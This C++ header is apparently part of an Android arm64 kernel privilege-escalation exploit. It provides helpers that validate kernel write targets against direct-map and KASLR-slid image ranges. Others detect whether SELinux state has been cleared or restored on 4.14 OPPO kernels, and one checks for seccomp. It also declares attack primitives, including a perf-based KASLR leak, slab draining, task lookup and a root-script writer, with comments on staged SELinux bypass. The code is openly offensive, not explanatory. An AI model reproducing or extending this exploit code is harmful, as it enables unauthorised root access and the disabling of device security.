#ifndef LSPRIVILEGE_EXPLOIT_OPS_HPP
#define LSPRIVILEGE_EXPLOIT_OPS_HPP

#include "common.h"
#include "support/status.hpp"

#include <array>

namespace lsprivilege::attack {
    /* Shared timeline and execution-settings accessors. These stay inline so the
 * hot paths (PI workers) keep the exact code shape they had when this lived
 * in main.cpp. */
    inline struct timespec &exploit_t0(void) {
        static struct timespec t0;
        return t0;
    }

    inline void timer_reset(void) {
        clock_gettime(CLOCK_MONOTONIC, &exploit_t0());
    }

    inline double timer_ms(void) {
        return lsprivilege::runtime_time::runtime_elapsed_ms(&exploit_t0());
    }

        inline int32_t in_direct_map(uintptr_t target) {
        return target > lsprivilege::kernel::DIRECT_MAP_BASE &&
               target < lsprivilege::kernel::g_direct_map_end;
    }

    /* When the perf KASLR leak succeeds, image symbols resolve to
     * nominal_image + kaslr_slide and stay inside the arm64 kernel-image
     * window below the linear map. Direct-only consumers (KernelSnitch,
     * perf register filtering, the W5 H pointer check) keep using
     * in_direct_map(); write stages accept either domain. */
    inline int32_t in_kernel_image_alias(uintptr_t target) {
        const auto &addresses = lsprivilege::session::g_exploit_session.addresses;
        if (!addresses.image_alias_enabled) return 0;
        const uintptr_t image_start =
                lsprivilege::kernel::KIMAGE_TEXT_BASE + addresses.kaslr_slide;
        if (image_start < lsprivilege::kernel::KIMAGE_TEXT_BASE) return 0;
        return target >= image_start && target < lsprivilege::kernel::DIRECT_MAP_BASE;
    }

    inline int32_t in_valid_write_target(uintptr_t target) {
        return in_direct_map(target) || in_kernel_image_alias(target);
    }

    /* 4.14 has no selinux_state.enforcing (CONFIG_SECURITY_SELINUX_DEVELOP
     * unset, raw 4.14: struct selinux_state has no enforcing bool) and
     * /sys/fs/selinux/enforce always reads '1'. The 4.14 W1 clears the head of
     * selinux_state (disabled/checkreqprot/initialized/...), after which
     * security_sid_to_context() returns -EINVAL for our non-initial SID, so
     * reading /proc/self/attr/current fails with EINVAL. */
    inline int32_t selinux_4_14_state_cleared(void) {
        lsprivilege::support::UniqueFd cfd(open("/proc/self/attr/current", O_RDONLY | O_CLOEXEC));
        if (!cfd.valid()) return 0;
        std::array < char, 64 > b{};
        const ssize_t n = read(cfd.get(), b.data(), b.size());
        return n < 0 && errno == EINVAL;
    }

    /* W4 (4.14 OPPO, CONFIG_SECURITY_SELINUX_DEVELOP unset): a leaf=0 Zero
     * value write restores a nonzero initialized byte at selinux_state+2,
     * so the old in-memory policy answers SID->context again.  Parent stays
     * a normal shell task; reading its own attr/current then succeeds. */
    inline int32_t selinux_4_14_state_restored(void) {
        lsprivilege::support::UniqueFd cfd(open("/proc/self/attr/current", O_RDONLY | O_CLOEXEC));
        if (!cfd.valid()) return 0;
        std::array < char, 64 > b{};
        const ssize_t n = read(cfd.get(), b.data(), b.size());
        return n > 0;
    }

    inline int32_t check_selinux_off(void) {
        const lsprivilege::profile::kernel_offsets *values =
                lsprivilege::session::g_exploit_session.profile.values();
        if (values && values->meta.kernel_major == 4) {
            return selinux_4_14_state_cleared();
        }
        lsprivilege::support::UniqueFd efd(open("/sys/fs/selinux/enforce", O_RDONLY | O_CLOEXEC));
        if (!efd.valid()) {
            /* untrusted_app often cannot read enforce while SELinux is enforcing. */
            return 0;
        }
        std::array < char, 4 > b{};
        read(efd.get(), b.data(), b.size());
        return b[0] == '0';
    }

    inline int32_t enforce_readable(void) {
        lsprivilege::support::UniqueFd efd(open("/sys/fs/selinux/enforce", O_RDONLY | O_CLOEXEC));
        return efd.valid() ? 1 : 0;
    }

    inline int32_t process_has_seccomp(void) {
        /* The app flow runs inside zygote, whose seccomp filter blocks
     * finit_module(2). The adb/shell flow has no filter (Seccomp: 0), and
     * fork() inherits that, so the W2 child does not need W3 there. */
        FILE *status = fopen("/proc/self/status", "r");
        if (!status) return 0;
        auto close_status = lsprivilege::support::make_scope_exit(
            [status]() noexcept { fclose(status); });
        char line[256];
        int32_t seccomp = 0;
        while (fgets(line, sizeof(line), status)) {
            if (strncmp(line, "Seccomp:", 8) == 0) {
                seccomp = atoi(line + 8);
                break;
            }
        }
        return seccomp != 0;
    }

    /* Launch: profile installation, validation and address resolution. */
    void log_execution_settings(const struct lsprivilege::profile::kernel_offsets *profile);

    void resolve_profile_addresses(void);

    void install_profile(const struct lsprivilege::profile::kernel_offsets &decoded);

    /* Attack primitives that stay in exploit_ops.cpp. */
    void apply_iomem_cache(void);

    void slab_drain(void);

    void write_root_script(void);

    uintptr_t perf_find_task(void);

    /* Leak the arm64 KASLR slide from perf PERF_SAMPLE_IP samples of known
     * text symbols; returns 0 when fewer than two distinct nominal symbols
     * agree on an aligned, in-range slide (caller keeps the memstart path). */
    uintptr_t perf_leak_kernel_slide(void);

    /* One labeled timing line plus a log flush; a function keeps the call-site
     * shape the TIMER macro had, without the macro. */
    inline void timer_mark(const char *label) {
        pr_info("[T+%.0fms] %s\n", timer_ms(), label);
        lsprivilege::support::log_sync();
    }
} // namespace lsprivilege::attack

#endif
